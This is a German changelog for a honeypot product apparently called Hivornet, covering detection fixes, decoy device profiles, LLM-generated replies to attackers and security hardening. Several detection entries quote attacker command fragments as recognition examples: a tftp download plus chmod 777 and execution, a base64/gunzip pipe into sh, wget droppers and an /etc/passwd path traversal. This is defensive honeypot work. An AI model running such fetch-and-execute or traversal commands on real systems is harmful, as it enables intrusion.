- **URLhaus: „User unknown, please visit … and try again“ stand als „gesendet“ im Protokoll.** URLhaus konnte die Meldung keinem Konto zuordnen: Der Schlüssel ging nur als Kopfzeile mit, die API-Dokumentation verlangt ihn als Feld der Anfrage. Jetzt geht er an beiden Stellen mit. Lehnt URLhaus trotzdem ab, gilt das als Fehler (vorher „gesendet“), die Adressen bleiben ungemeldet und kommen später wieder dran, der Kanal pausiert eine Stunde, und die Meldung sagt, ob der Schlüssel wenigstens für Abfragen gilt. Auch MalwareBazaar nennt bei abgelehntem oder gesperrtem Schlüssel den Grund.

### Behoben (Erkennung, geprüft an einer echten Instanz)
- **HTTP-Anfrage an Telnet galt als „TELNET-Einbruch“ (Stufe 3).** Cowrie nahm bei der Anmelderegel „nach N Versuchen“ auch eine Kopfzeile als Login an („User-Agent: …“ / „Accept: */*“); die restlichen Kopfzeilen kamen als Befehle. Cowrie lehnt HTTP-Anfrage- und Kopfzeilen an der Anmeldung jetzt immer ab (neue Cowrie-Anpassung, der Updater trägt sie nach). Schon gespeicherte Fälle zählen als fremdes Protokoll (Abtasten, Merkmal „HTTP auf fremdem Port“), nicht als Login, Befehl oder in der Kennzahl „Logins angenommen“.
- **Leere Eingaben (nur Enter) zählten als ausgeführte Befehle** und hoben einen Login auf Stufe 3. Cowrie-Ereignisse ohne Eingabe werden verworfen; vorhandene zählen nicht mehr mit.
- **„enable\x00 / linuxshell\x00“ erschien unter den Zugangsdaten.** Mirai-Varianten hängen ein Nullbyte an; jetzt sind das wie ohne Nullbyte Befehle an der Login-Abfrage. Cowrie-Zugangsdaten und -Befehle an Telnet kommen ohne angehängtes `\x00` an.
- **Mirai-Telnet-Folgen ohne Probe-Applet wurden nicht als IoT-Botnetz erkannt** (enable, system, shell, linuxshell, `ping ;sh`, nacktes `/bin/busybox`, Gafgyt-Kennung als Hex-Echo, Dateien `.x86_64`). Sie liefen als „TELNET-Einbruch“ ohne Merkmal.
- **Nachladen in Einzelschritten blieb unerkannt:** `tftp -g -r x86_64 -l q host`, dann `chmod 777 q`, dann `./q` ergibt jetzt „Nachladen und Ausführen“ (T1105), auf der Seite Angriffe, im Bericht und in der Angriffskette. tftp-Aufrufe liefern eine Nachlade-Adresse (`tftp://host/datei`).
- **IoT-Botnetz trug immer MITRE T1105** (Ingress Tool Transfer), auch ohne Nachladen. Jetzt nur T1059.004; T1105 kommt mit „Nachladen und Ausführen“ oder einem Download.
- **URL-Kodierung galt als Verschleierung, dekodierte Web-Pfade als Shell-Befehle:** `archive?path=%2Fusr%2Fbin%2F` (Docker-API) bekam „Verschleierung“, `/..%2F..%2Fetc%2Fpasswd` zusätzlich „Konto ändern“. URL-Dekodiertes wird nur noch in seiner Gruppe geprüft; Base64, Hex und Oktal bleiben Verschleierung.
- **Base64 aus gzip (`echo H4sI… | base64 -d | gunzip | sh`) wurde nicht entschlüsselt.** Jetzt entpackt (höchstens 256 KB, auch gekürzte Daten), Muster und Nachlade-Adressen darin werden erkannt.
- **SSH-Weiterleitungen (direct-tcpip) zählten als „Web-Anfragen“** – auf der Angriffskarte, im Dashboard und mit leerem Pfad. Jetzt eigener Zähler „Weiterleitungsversuche (SSH-Tunnel)“, Liste der Tunnel-Ziele und Merkmal „Tunnel über SSH“ (T1090). Beim ersten Start bucht der Hive vorhandene Weiterleitungen in den Stundenzählern einmalig um; das Dashboard zählt sie nicht mehr als Web-Anfragen.
- **Top-Listen nach den neuen Regeln:** Beim ersten Start zählt der Hive Zugangsdaten, Befehle, Muster und Adressen im Hintergrund einmal neu, damit z. B. „enable\x00 / linuxshell\x00“ aus den Zugangsdaten verschwindet.
- **Datei-Upload per SCP/SFTP ohne Merkmal:** Stufe „Datei nachgeladen“ stimmte, Muster und MITRE fehlten. Jetzt Merkmal „Datei hochgeladen“ (T1105).
- **Dropper-Adressen an der Login-Abfrage** (Bot tippt `wget http://…` blind in die Anmeldung) fehlten unter den Nachlade-Adressen.

## [0.9.4-beta] – 2026-11-22

**Update:** Raspberry Pi per Knopf; der Updater schaltet den neuen Zeitgeber `hivornet-memstat.timer` ein.

### Behoben
- **Hardware-Monitor auf dem Raspberry Pi (z. B. Pi 3): Speicher je Dienst und Stromversorgung fehlten.** Raspberry Pi OS schaltet die Speicherverwaltung der cgroups ab Werk ab, `memory.current` gibt es dann nicht; die Firmware-Bits zur Drosselung sind auf älteren Modellen nicht lesbar. Jetzt schreibt `hivornet-memstat` (root, jede Minute, nur lesend) den Speicher von Hive, Honeypot und Cowrie in eine Statusdatei, die der Hive liest – ohne neue Rechte. Unterspannung kommt ersatzweise vom Treiber `rpi_volt`.
- **Hinweis, wenn die Speichergrenzen der Dienste nicht greifen:** Ist die Speicherverwaltung aus, stehen die Grenzen (MemoryMax) nur in den Dienstdateien. Der Hardware-Monitor sagt das jetzt und nennt die Abhilfe (`cgroup_enable=memory` in `/boot/firmware/cmdline.txt`).

## [0.9.3-beta] – 2026-11-21

**Update:** Raspberry Pi per Knopf (System → Updates); der Updater trägt die Cowrie-Anpassungen und das Token für die KI-Antworten nach und startet Cowrie neu. Docker: `sh update.sh`. Die KI-Antworten in der SSH-Shell wirken erst, wenn unter Einstellungen die KI-Antworten eingerichtet und für die Shell eingeschaltet sind.

### Neu
- **Verweildauer nach dem Login** (Erkenntnisse): Kennzahlen je Dienst, wie lange Angreifer nach einem angenommenen Login bleiben, wie viele Befehle sie schicken und wie oft sie ohne Befehl gehen; Grundlage für einen Vorher/Nachher-Vergleich.
- **Cowrie besteht die Prüfreihe der Bots:** `/proc/self/stat` und `/proc/self/status` liefern echte Werte. Daran scheiterte Cowrie bisher, und die Bots gingen nach der Prüfung.
- **Feste Persona je Angreifer** in Cowrie: gleicher Rechnername, Kernel, Laufzeit und Prozessliste bei jedem Besuch derselben IP, nach 7 Tagen ein neues Gerät.
- **Glaubwürdige Zeiten in der Telnet-Shell:** gestreute Wartezeiten je Befehl, Mindestdauer für Modellantworten, `wget`-Fehler wie bei BusyBox.
- **Sprachmodell für unbekannte Befehle in der SSH-Shell:** Cowrie fragt über den Hive (Verlauf der letzten 10 Befehle, fester Systemzustand je Sitzung, höchstens 8 Fragen je Sitzung, Mindestdauer 0,9–2,8 s); es gelten die Kosten- und Mengengrenzen der KI-Antworten. Cowrie darf dafür nur 127.0.0.1:8089 erreichen, mit einem eigenen Token, das ausschließlich die KI-Antworten öffnet.
- **SSH 22 und Telnet 23 fest in der Port-Liste** (Einstellungen → Honeypot → Ports und Modi): Die Cowrie-Ports stehen oben als feste, nicht änderbare Zeilen mit dem Hinweis „Im Router freigeben“; darüber erklärt ein Kasten, dass alle aktiven Ports der Liste weitergeleitet werden müssen, auch 22 und 23. In Docker stehen dort die Cowrie-Ports der NAS aus der .env. Anlass: Nach der Liste freigegeben, fehlten 22 und 23, und SSH blieb einen halben Tag still.
- **Größe der Datenbank einstellbar** (Einstellungen → Daten → „Speicherplatz der Datenbank“, nur Admins): Grenze in GB mit Vorschlag (ein Viertel des Datenträgers, höchstens 10 GB) und Obergrenze aus dem Datenträger: höchstens die Hälfte und nur so viel, dass bei voller Datenbank mindestens 2 GB bzw. 15 % (höchstens 20 GB) frei bleiben, für Cowrie-Logs, Updates, System und Sicherungen. In Docker zählt das Volume des Hosts; die neue Variable `HIVE_MAX_DB_CAP_MB` setzt dort bei Bedarf eine harte Obergrenze. `HIVE_MAX_DB_MB` bleibt die Vorgabe, die Einstellung hat Vorrang.
- **Automatisch erweitern** (abschaltbar, Standard aus): Ist die Datenbank zu 90 % voll, hebt der Hive die Grenze um ein Viertel an (mindestens 512 MB), bis zur Obergrenze; danach löscht er wie bisher die ältesten Ereignisse. Jede Erweiterung wird protokolliert und auf der System-Seite angezeigt, an der Obergrenze erscheint eine Warnung.
- System-Seite und Hardware-Monitor zeigen Grenze, Obergrenze und was passiert, wenn die Datenbank voll ist. Ohne automatische Erweiterung warnt die System-Seite ab 90 %, solange sich die Grenze noch anheben ließe.

### Behoben
- **Dashboard: „Gerade aktiv“ zeigte nach zwei Minuten nur noch „Lade …“.** Die stille Aktualisierung baute die Liste leer neu auf, bis die Abfrage zurück war; die Abfrage wartete auf dem Pi zudem mehrere Sekunden hinter dem Neuberechnen der Top-Listen „ohne Dauer-Brute-Force“. Jetzt übernimmt die Liste ihren bisherigen Stand, und die Top-Listen liefern sofort den letzten Stand und rechnen im Hintergrund neu.
- **Stiller SSH-Port wurde nicht gemeldet.** Die Hinweise zu stillen Ports erfassen nur die Ports des Honeypots, nicht Cowrie (SSH 22). Jetzt warnt die Seite System, wenn Port 22 vorher lebhaft war (mindestens 50 Verbindungen in 7 Tagen), seit sechs Stunden still ist und andere Ports noch Verbindungen sehen; der Hinweis nennt Router-Weiterleitung, Sperre des Anbieters und die Drossel als Ursachen und wie man sie prüft.
- **„Letztes Ereignis“ von Cowrie stand nach jedem Neustart des Hive auf 0001.** Der Zähler lag nur im Speicher; dadurch fehlte auch der Hinweis „Seit … kein Cowrie-Ereignis“. Jetzt gilt nach dem Neustart die letzte SSH-Verbindung aus der Datenbank.

## [0.9.2-beta] – 2026-11-20

**Update:** Raspberry Pi per Knopf (System → Updates), Docker: `sh update.sh`.

### Neu
- **Hardware-Monitor** im Reiter System: Ringanzeigen für CPU, Arbeitsspeicher, Temperatur und Speicherplatz (Farbe nach Schwellen), Verlauf der letzten Stunde mit Werten beim Darüberfahren, Arbeitsspeicher je Dienst mit seiner Grenze (Pi: Hive, Honeypot, Cowrie; Docker: eigener Container), Last, Kerne, Laufzeit, Modell und auf dem Pi Unterspannung oder Drosselung. Gemessen wird alle 15 Sekunden, nur lesend aus /proc und /sys, ohne neue Rechte. In Docker zeigen CPU und Arbeitsspeicher die Werte des Hosts.

### Behoben
- **Angreiferseite stürzte bei Gruppen ab** („Cannot read properties of null“), wenn eine IP nur über eine weitere IP zur Gruppe gehört: Die Begründungsliste ist jetzt nie leer-null, die Seite fängt den Fall zusätzlich ab.
- **„Ohne Dauer-Brute-Force“ wirkt jetzt vollständig:** Bisher fielen nur die verdichteten Versuche weg; Versuche bis zur Erkennung und Läufe von vor dem Update blieben in den Top-Listen, sodass der Schalter oft nichts änderte. Jetzt fällt alles von markierten IPs heraus (Zugangsdaten, Befehle, Clients, Netzbetreiber), auch rückwirkend. Markiert sind IPs, die in den letzten sieben Tagen als Dauer-Brute-Force gelten, und IPs mit verdichteten Versuchen im Zeitraum. Rohdaten bleiben vollständig.
- Test der Bot-Prüfung wartet auf das Speichern (scheiterte sporadisch unter dem Race-Detector).

## [0.9.0-beta] – 2026-11-20

**Update:** Docker: `sh update.sh`. Raspberry Pi per Knopf (System → Updates); der Updater übernimmt die geänderte Cowrie-Dienstdatei, startet Cowrie neu und schaltet den neuen Zeitgeber `hivornet-brute-bans.timer` ein. Danach unter Einstellungen → Honeypot einmal die **Zeitzone** speichern (Vorschlag aus dem Browser).

### Neu
- **Zeitzone als Einstellung** (Einstellungen → Honeypot): Uhrzeiten, die der Hive selbst schreibt (Angriffsbericht, Wochenbericht, KI-Texte, Fehlermeldungen), und seine Zeitpläne („Wochenbericht montags ab 8 Uhr“) richten sich nach ihr. Vorschlag aus der Zeitzone des Browsers; ohne Einstellung gilt die Umgebungsvariable `TZ`, sonst UTC. Die Zonendaten sind eingebettet.
- **Zusammengehörige IPs:** Die Angreiferseite zeigt „Gehört vermutlich zu …“ mit Begründung, Angriffslisten ein dezentes Merkmal „Gruppe · N IPs“. Gebündelt wird nur bei derselben Zugangsdatenliste (mindestens 10 Kombinationen), derselben Nachlade-Adresse oder Wallet, oder wenn ein seltener Fingerabdruck, dieselbe Befehlsfolge oder dieselben ersten 20 Zugangsdaten in derselben Reihenfolge mit demselben Netz (/24) bzw. Netzbetreiber zusammentreffen. Netz, Netzbetreiber oder zeitliche Nähe allein genügen nie.
- **Dauer-Brute-Force: gedrosselt oder gesperrt?** Auf dem Raspberry Pi schreibt ein Zeitgeber jede Minute die Sperrliste der Drossel in eine Statusdatei; der Hive liest nur diese Datei und bekommt keine Rechte an der Firewall. „Gerade aktiv“, Angriffe und Angreiferseite zeigen bei aktiven Dauer-Brute-Forcern z. B. „wird gedrosselt (6/min, Spitze 20) · gesperrt bis 14:05“; im Docker-Betrieb ehrlich „Status je IP unbekannt“.
- **Statistiken ohne Dauer-Brute-Force:** Die Top-Listen Zugangsdaten, Befehle, Clients und Netzbetreiber (Dashboard und „Zugangsdaten“) lassen standardmäßig die verdichteten Versuche erkannter Dauer-Brute-Forcer weg; je Brute-Forcer zählen nur die Versuche bis zur Erkennung. Schalter „einblenden“ (im Browser gemerkt); die Kennzahl Login-Versuche nennt den Anteil. Rohdaten bleiben vollständig. Netzbetreiber erst für Daten ab dieser Version.
- **Angreiferseite bei vielen Angriffen: Zusammenfassung zuerst.** Ab dem 4. Angriff einer IP steht oben eine Auswertung über alle Angriffe, die die Aufbewahrung hält (auf dem Hive berechnet): Anzahl und Tage, Rhythmus, angenommene Logins, Zeitstreifen mit einem Punkt je Angriff (Farbe = Stufe, Nächte dunkel), Stufen, in Sätzen was er gemacht hat, häufigste Zugangsdaten und alle Befehle in Reihenfolge. Darunter die letzten 3 Angriffe als Karten, ältere auf Knopfdruck als kompakte Zeilen, die sich aufklappen lassen. Bis 3 Angriffe bleibt die Seite wie bisher.
- **Dateien sammeln: „Nicht geholt (mit Grund)“** listet Nachlade-Adressen, die der Hive bewusst nicht geholt hat (ftp/tftp, Forschungsscanner, eigene Adresse, Limits …).

### Geändert
- **Schneller:** Erkenntnisse, Kampagnen, Exploits und die Seite „Angriffe“ nutzen einen gemeinsamen Schnappschuss der Angriffe der letzten sieben Tage (voller Aufbau im Hintergrund, dazwischen nur IPs mit neuen Ereignissen). Mit 185.000 Testereignissen auf einem Desktop: Erkenntnisse 586 → 18 ms, Kampagnen 529 → 28 ms, Exploits 517 → 5 ms; auf dem Pi bisher je etwa 7 Sekunden. Neue Ereignisse erscheinen dort spätestens nach 20 Sekunden; ungenutzt gibt der Hive den Schnappschuss nach 20 Minuten frei.
- **Angriffsfamilien:** Zufallskennungen mitten in Wörtern (`check_<hex>_small_control`) und Zufallsnamen aus gemischter Schreibung (`busybox aSkcLraK`, Wallet-Adressen) gelten als Platzhalter; eine fast vollständig enthaltene Befehlsfolge gehört zur selben Familie; gleich benannte Familien bekommen den Anfang ihres ersten Befehls dazu.

### Behoben
- **Cowrie auf dem Pi ohne Mitschnitte und Downloads:** Die Ordner `lib/tty` und `lib/downloads` fehlten („Failed to open TTY log“); jetzt legt sie die Dienstdatei an.
- **Uhrzeiten in UTC:** Angriffsbericht, Wochenbericht und KI-Texte nannten auf dem Pi und im Container UTC-Zeiten (siehe Zeitzone).
- **Angriffsbericht** nannte als Zahl der verschiedenen Kombinationen die Länge der auf 40 gekürzten Liste („1000 Login-Versuche mit 40 verschiedenen Kombinationen“); jetzt die echte Zahl.
- **Dateien sammeln** sah nur die letzten 30 Minuten: Adressen von vor dem Einschalten, aus einem Neustart oder Update oder einer abgebrochenen Runde wurden nie geholt. Jetzt ab der letzten vollständigen Runde (beim ersten Mal 24 Stunden, höchstens 48).

## [0.8.0-beta] – 2026-11-20

**Update:** Raspberry Pi per Knopf (System → Updates, Kanal „Vorabversionen“), kein neues Image nötig. Ab dieser Version spielt der Pi nur noch signierte Veröffentlichungen ein; das Update auf 0.8.0-beta selbst übernimmt noch der bisherige Updater. Docker: `sh update.sh`, danach `sudo sh tools/firewall.sh`; wer die neue Drossel für Dauer-Brute-Forcer nutzen will, stattdessen den Aufruf aus Einstellungen → Honeypot → Dauer-Brute-Force. Beim ersten Start zählt der Hive die Top-Listen einmal neu (neue Exploit-Regeln, Fremdprotokolle). Die neuen Weitergabe- und KI-Funktionen sind zunächst aus; die eigene öffentliche Adresse wird ab dem Start automatisch ermittelt (abschaltbar).

### Neu
- **Exploit-Erkennung mit Produkt und CVE:** rund 200 Regeln für Router, Kameras, VPN-Gateways, Atlassian, Exchange, Java/Spring, CMS, PHP, Docker-API, Tomcat und mehr. Jede Regel unterscheidet Abtasten (Probe) und Ausnutzung; eine Ausnutzung verdrängt die Probe desselben Produkts. Neue Tabelle **„Exploits nach Produkt“** in der Auswertung, Details an Angriffskarte und Bericht, Suchfelder `regel:` und `produkt:`.
- **Lückendetails (CVE):** CISA-KEV wird täglich lokal geladen, NVD und EPSS werden gedrosselt nachgeschlagen und zwischengespeichert; es gehen nur CVE-Nummern hinaus. Abschaltbar, optional mit NVD-Schlüssel.
- **KI-Regelvorschläge:** Für Exploits ohne Zuordnung schlägt die KI Produkt, CVE und Regel vor; Ausdruck und CVE werden geprüft, angenommene Regeln gelten sofort.
- **Web-Köder:** glaubwürdige Seiten für FortiGate, Ivanti, Cisco ASA, Hikvision, ONVIF, Tomcat, Jira und Keycloak mit „verwundbaren“ Antworten für bekannte Lücken. Anmeldungen und Exploits antworten bewusst langsam. Einstellung „Köder“ beim Geräteprofil (passend zum Profil, alle, aus).
- **Weitergabe an die Community** (jeweils opt-in, mit Probemodus und Tageslimit): Nachlade-Adressen an **URLhaus** melden, **Dateien sammeln** in eine Quarantäne (eigener abgesicherter Download, keine Verbindungen ins LAN, Größen- und Zeitgrenzen), **MalwareBazaar** (Hash nachschlagen, unbekannte Programme hochladen) und stündliche Meldungen an **DShield** (eigene Adresse wird nie gesendet).
- **Weitere KI-Funktionen** (je einzeln schaltbar, gemeinsames Tagesbudget): KI-Wochenbericht, Kurzanalyse schwerer Angriffe (je Angriffsfamilie ein Aufruf), Suche in Alltagssprache (Vorschlag wird geprüft und erst nach Klick angewendet), „Mit KI erklären“ für Befehle und nachgeladene Skripte.
- **Stille Ports:** Der Hive merkt sich, seit wann ein Port läuft, und weist auf Ports ohne jede Verbindung hin (z. B. vom Provider gesperrt).
- **Hostname-Prüfung** nach RFC 952/1123 mit Hinweis beim Tippen und Vorschlag; neue ungültige Namen werden abgelehnt.

- **Dauer-Brute-Force erkennen und verdichten:** Meldet sich eine IP über lange Zeit sehr oft an (Standard: 200 Logins über 30 Minuten, höchstens 3 Clients bzw. HASSH), markiert der Hive sie als Dauer-Brute-Forcer – sichtbar auf der Angriffskarte und beim Angreifer, als Suchfeld `dauer:ja` und als Filter „Dauer-Brute-Force ausblenden“. Ab dann speichert er fehlgeschlagene Logins und die Verbindungen drumherum nur noch gesammelt (höchstens alle fünf Minuten eine Sammelzeile je IP und Dienst). Kennzahlen, Angreiferliste und die Zähler je Kombination bleiben vollständig; angenommene Logins und alles danach, Befehle, Downloads, Köder, eigene Netze und „Nie sperren“ bleiben immer einzeln. Einstellungen → Honeypot → Dauer-Brute-Force.
- **Drossel in der Firewall (abschaltbar, Standard aus):** begrenzt neue Verbindungen zu Cowrie (SSH, Telnet) je Quell-IP (Standard 6 je Minute, Spitze 20, danach 15 Minuten gesperrt). Raspberry Pi: in der Web-UI einschalten, angewendet über nftables. Docker: `BRUTE_LIMIT=1 sudo -E sh tools/firewall.sh` (Werte über `BRUTE_RATE`, `BRUTE_BURST`, `BRUTE_BAN`, `BRUTE_ALLOW`; die UI zeigt den passenden Aufruf). Private Netze, eigene Netze und „Nie sperren“ werden nie gedrosselt; scheitert die Drossel, bleibt die Netzsperre unverändert aktiv.
- **Eigene öffentliche Adresse automatisch:** Der Hive ermittelt die Adresse des Anschlusses stündlich (api.ipify.org, für IPv6 api6.ipify.org) und merkt sich frühere Adressen 30 Tage. Sie und eigene Namen (Domain des Reverse-Proxys, DynDNS) gehen nie an Sprachmodelle, URLhaus, MalwareBazaar, DShield oder in AbuseIPDB-Kommentare; Nachlade-Adressen, die auf den eigenen Anschluss zeigen, werden nie geholt. Bisher kannte der Hive die Adresse nur nach einer Abfrage unter System → „Wie Shodan dich sieht“, und sie veraltete beim nächsten Adresswechsel. Einstellungen → Zugang und Sicherheit → Eigene öffentliche Adresse (abschaltbar).

### Geändert
- **KI-Webantworten:** Produkt wird aus dem Pfad erkannt, feste Produkthinweise je Pfadfamilie, doppelt maskierte Antworten (wörtliches `\n`) werden entmaskiert. 404 und Zufalls- oder Scannerpfade gehen nicht mehr ans Modell.
- **Fremdprotokolle als ein Ereignis:** HTTP-Anfragen, TLS-Handshakes und Binärdaten an Redis, FTP, SMTP, Telnet, MySQL und PostgreSQL zählen nicht mehr als Befehle oder Zugangsdaten je Zeile, sondern als ein Abtast-Ereignis. Behebt überhöhte Redis-Zähler.
- **Geräteprofil** zeigt vor dem Speichern, wie viele Verbindungen die abgeschalteten Dienste zuletzt pro Woche brachten.
- Beim Pi-Update werden geänderte Beobachter-Units (`.path`) neu gestartet, damit sie neue Pfade sofort beobachten.

### Sicherheit
- **Signierte Veröffentlichungen:** Die Prüfsummen jeder Veröffentlichung sind mit Ed25519 signiert (`SHA256SUMS.sig`). Der Raspberry Pi spielt ein Update nur ein, wenn das bereits installierte Programm die Signatur bestätigt; unsignierte oder veränderte Veröffentlichungen werden abgelehnt. Bisher kam die Prüfsumme aus derselben Quelle wie das Paket. Das Update auf diese Version selbst wird noch vom alten Updater ohne Signaturprüfung eingespielt; ab dann gilt die Prüfung.
- KI-Webantworten: Vom Modell gesetzte Cookies werden nur noch als „Name=Wert; Path=/; HttpOnly“ übernommen, ohne Domain-Angabe, ohne `__Host-`/`__Secure-`-Präfix und nie unter dem Namen des Sitzungs-Cookies der Web-UI. Läuft die Hive-UI auf demselben Host, konnte ein solches Cookie sonst die Anmeldung dort überdecken.
- Weitergabe: Nachlade-Adressen, in denen die eigene öffentliche IP oder der Hostname eines Honeypots vorkommt, werden weder an URLhaus gemeldet noch geholt; Dateien mit diesen Angaben gehen nicht an MalwareBazaar.
- DShield: Referer, Origin, Weiterleitungs-Köpfe und Cookies werden nicht mehr mitgesendet. Web-Anfragen gehen nur noch hinaus, wenn die eigene öffentliche Adresse bekannt ist (System → „Wie Shodan dich sieht“).
- Dateien sammeln: Die Platzgrenze der Quarantäne gilt vor jedem Download, nicht nur bei der stündlichen Aufräumrunde. Der abgesicherte Download sperrt zusätzlich IPv4-kompatible und SIIT-IPv6-Adressen sowie 192.88.99.0/24.
- Lückendetails: Nur Admins lösen NVD-Abfragen aus. Werte von NVD und EPSS werden auf gültige Bereiche und Längen begrenzt.
- Raspberry Pi: Die Datenbank des Hive (Passwort-Hash, API-Schlüssel) ist nur noch für den Hive lesbar (`StateDirectoryMode=0700`, `UMask=0077`). Honeypot und Cowrie sehen `/var/lib/hivornet` gar nicht mehr.
- Raspberry Pi: Die Web-UI (Port 8088) ist am Honeypot-Anschluss nur noch aus privaten IPv4-Netzen erreichbar. Steht der Pi als „Exposed Host“ oder in einer DMZ, war die Anmeldeseite vorher aus dem Internet offen.
- Die Ersteinrichtung geht nur noch aus dem Heimnetz (privat, Loopback, Link-local, CGNAT); `HIVE_SETUP_ANY_ADDR=1` hebt das auf. Vorher konnte ein Fremder einem offen erreichbaren Hive zuvorkommen und das Admin-Passwort setzen. Den Standort zeigt `GET /api/setup` nur noch dem Heimnetz.
- Honeypot: Der Tomcat-Köder ließ sich über Zeilenumbrüche im Kontextpfad dazu bringen, eigene Kopfzeilen zu senden, auch Cookies. Steuerzeichen werden abgelehnt, und HTTP-Antworten verwerfen jede Kopfzeile mit Steuerzeichen.
- Honeypot: Sitzungen außerhalb des Tarpits enden nach 20 Minuten. Grenzen für Verbindungen, Tarpit, Ereignisse und Sprachmodell zählen IPv6-Absender je /64. ADB nimmt höchstens 64 KB je Nachricht an.
- Sperrliste und AbuseIPDB werten nur noch Ereignisse vertrauter Sensoren aus. Ein nicht vertrauter Sensor konnte vorher einem echten Angriff erfundene Anmeldungen und Befehle hinzufügen.
- URLhaus meldet im Modus „nur bestätigte“ nur noch Adressen, deren Datei als Schadsoftware erkannt wurde (Programm oder eindeutiges Schadskript). Vorher genügte jede geholte Datei ohne HTML.
- Der KI-Angriffsbericht ersetzt die eigene öffentliche IP, private Adressen und eigene Hostnamen, grenzt die Angreiferdaten ab und verwirft manipulierte Antworten, wie die übrigen KI-Funktionen. Diese ersetzen jetzt ebenfalls eigene Hostnamen.
- API-Schlüssel (AbuseIPDB, abuse.ch, GreyNoise, NVD) werden bei einer Weiterleitung auf einen anderen Host nicht mehr mitgeschickt. Den Fehlertext der KI sehen nur Admins.
- Hive: Werte von Sensoren werden strenger geprüft. Dauern sind begrenzt (ein Überlauf der Summen ließ Schreibvorgänge scheitern), `tty`-Ereignisse kommen nur vom Cowrie-Leser, und Lebenszeichen werden gekürzt, mit höchstens 256 Ports je Sensor.
- Hive: Dateien aus den Cowrie-Ordnern werden ohne Verweis und ohne Blockade an FIFOs geöffnet.
- Antworten des Sprachmodells für Webseiten werden verworfen, wenn ein Skript Cookies oder Browser-Speicher setzt oder Daten per Beacon verschickt.

## [0.7.5-beta] – 2026-11-19

**Update:** Raspberry Pi per Knopf (System → Updates, Kanal „Vorabversionen“), kein neues Image nötig. Docker: `sh update.sh`, danach **`sudo sh tools/firewall.sh`** (neue, ausfallsichere Netzsperre). Beim ersten Start zählt der Hive die Top-Listen einmal neu (Java4Shell). Empfehlung: unter Einstellungen → Auswertung und KI den Zwischenspeicher der Sprachmodell-Antworten einmal leeren.

### Neu
- **Java4Shell (CVE-2026-114938):** Erkennung des veröffentlichten Auslösers für die Lücke im Base64-Dekoder von OpenJDK (volle 64er-Blöcke Base64 mit angehängtem „=“, in Kopfzeilen, Parametern und Body). Muster „Java4Shell“, CVE-Eintrag, MITRE T1190, Phase „Zugriff“ der Angriffskette, meldefähig bei AbuseIPDB. Hivornet selbst ist nicht betroffen (kein Java).
- **„Port hinzufügen“ schlägt den Port vor:** Wählt man in einer neuen Zeile den Dienst, springt der Port auf dessen üblichen Port (HTTP 80, Redis 6379, PostgreSQL 5432, Ollama 11434 …). Das geschieht nur, solange der Port in dieser Zeile nicht von Hand geändert wurde. Ist der Port schon belegt oder reserviert, steht ein Hinweis in der Zeile. SSH und Telnet gehören Cowrie; der Go-Honeypot bekommt dafür 2222 (SSH-Tarpit) und 2323 (Telnet). Die Standardports kommen vom Hive, sodass es nur eine Quelle gibt. Auf dem Raspberry Pi zeigt die Zeile sofort an, dass 22 und 23 für Cowrie reserviert sind, nicht erst beim Speichern.

### Geändert
- **Einstellungen neu geordnet:** Statt einer langen Seite gibt es fünf Unterseiten: **Honeypot** (Ports und Modi, Geräteprofil, Tarpit, Cowrie, Standort für die Karte), **Auswertung und KI** (KI-Auswertung, Antworten vom Sprachmodell, Schlüssel für GreyNoise und abuse.ch), **Weitergabe und Meldungen** (Benachrichtigungen, AbuseIPDB, Blockliste), **Zugang und Sicherheit** (eigenes Passwort, Benutzer, weitere Sensoren, eigene Netze, Reverse-Proxy) und **Daten und Wartung** (Aufbewahrung, Sicherung). Auf dem Handy lässt sich die Leiste seitlich wischen.
- **Jeder Bereich speichert nur sich selbst:** Der Knopf steht unten im Bereich und sagt, was er speichert („Ports speichern“, „Tarpit speichern“ …). Bisher speicherten „Speichern“ und „Zusatzfunktionen speichern“ jeweils viele entfernte Karten auf einmal. Ungespeicherte Änderungen markieren den Bereich, und wer die Seite verlässt, wird gefragt. Die Testnachricht nutzt die gespeicherten Einstellungen; die Blockliste speichert nicht mehr bei jeder Änderung sofort, sondern mit „Blockliste speichern“ („Neues Token“ gilt weiterhin sofort). Die Aufbewahrung der Rohdaten wird getrennt von der Sensor-Konfiguration gespeichert.
- **Geräteprofile stimmig über alle Dienste:** Telnet-Shell (`uname`, `/proc/cpuinfo`, `/proc/mounts`), Redis INFO, Docker `/info` und `/version`, PostgreSQL und Kubernetes melden jetzt dieselbe Architektur und denselben Kernel wie das Profil. Bisher meldete Telnet immer einen MIPS-Router, Redis und Docker dagegen x86_64. Docker-Kennungen (API-Version, Commit, Go-Version) passen zur gemeldeten Docker-Version. Fehlerseiten haben den Stil des gemeldeten Webservers (nginx, lighttpd, Boa) statt immer nginx. Das NAS-Profil ist durchgehend Debian 11 (bisher Synology-Kernel mit Debian). Der Router nutzt nicht mehr vsFTPd 2.3.4, eine bekannte Honeypot-Kennung. Das Sprachmodell erfährt die Architektur; gespeicherte KI-Antworten verfallen dadurch einmal.
- **Neue Geräteprofile:** IP-Kamera (BusyBox, ARM, Boa), Smart-Home-Zentrale (Raspberry Pi 4, Debian 12, MQTT) sowie Entwicklungs- und KI-Server (Ubuntu 24.04 mit Docker, Kubernetes, Ollama, Elasticsearch). Linux-Server, NAS und Router schlagen passendere Dienste vor. Das Profil „Bisher“ ändert sich nur beim Architektur-Widerspruch.
- **Geräteprofil:** Hostname und Profil stehen zusammen. Wahlweise schaltet das Profil die passenden Dienste ein und die übrigen aus; vorher zeigt die Karte, was sich ändert und welche Dienste noch fehlen.

### Sicherheit (drittes Audit)
- **Docker-Netzsperre ausfallsicher:** Neue Regeln werden vollständig aufgebaut und ersetzen die alten in einem Schritt; ein Fehler lässt die bisherige Sperre stehen. Die systemd-Unit startet vor Docker und hebt die Sperre beim Anhalten nicht mehr auf. Zusätzlich wird nach Quell-Netz gesperrt, falls die Bridges anders heißen. **Nach dem Update `sudo sh tools/firewall.sh` ausführen.**
- **Sensor:** Gefälschte UDP-Absender konnten den Speicher füllen; die Drossel-Tabelle ist begrenzt, UDP-Ereignisse haben eine Gesamtgrenze. Kleinere HTTP-Kopfzeilen, MySQL-Pakete ohne Vorab-Speicher, weiches Speicherlimit.
- **Antworten mit Sprachmodell:** Der Schutz vor Prompt-Injection prüft auch kodierte Eingaben (Prozent-Kodierung, `+`, Base64, Hex). Web-Antworten mit fremden Skripten, Formularzielen oder Weiterleitungen werden verworfen und mit eigener CSP ausgeliefert. IP-Adressen in Eingaben werden vor dem Aufruf durch Platzhalter ersetzt. Der Sensor begrenzt Anfragen selbst. **Empfehlung: den Zwischenspeicher der KI-Antworten nach dem Update einmal leeren.**
